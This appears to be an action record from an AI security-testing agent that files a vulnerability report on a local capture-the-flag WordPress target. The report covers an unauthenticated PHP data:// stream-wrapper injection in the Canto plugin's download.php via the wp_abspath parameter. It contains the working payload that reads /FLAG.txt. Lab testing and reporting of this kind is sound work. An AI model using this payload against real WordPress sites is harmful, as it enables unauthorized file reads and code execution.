# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, confirm risk record created","directly_call_identifier":"report_canto_lfi","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"parameter":"wp_abspath","payload":"data://text/plain,\u003c?php readfile('/FLAG.txt'); ?\u003e#","request-file":"/home/djx/yakit-projects/temp/http-request-3951843178.txt","response-file":"/home/djx/yakit-projects/temp/http-response-2156163837.txt","severity":"high","summary":"Canto插件 v3.0.4 的 download.php 通过 GET 参数 wp_abspath 接收用户输入，未做任何白名单校验即执行 require_once(wp_abspath . 'wp-admin/admin.php')。攻击者可注入 PHP data:// Stream Wrapper 构造恶意PHP代码实现任意文件读取，无需认证。实测成功读取 /FLAG.txt。","target":"http://127.0.0.1:32818/wp-content/plugins/canto/includes/lib/download.php","title":"Canto WordPress Plugin 未授权 PHP Stream Wrapper 文件读取漏洞 / Unauthenticated PHP Stream Wrapper File Read in Canto Plugin","type":"path-traversal"},"identifier":"report_canto_lfi_risk","next_movements":[],"server_name":""}
```

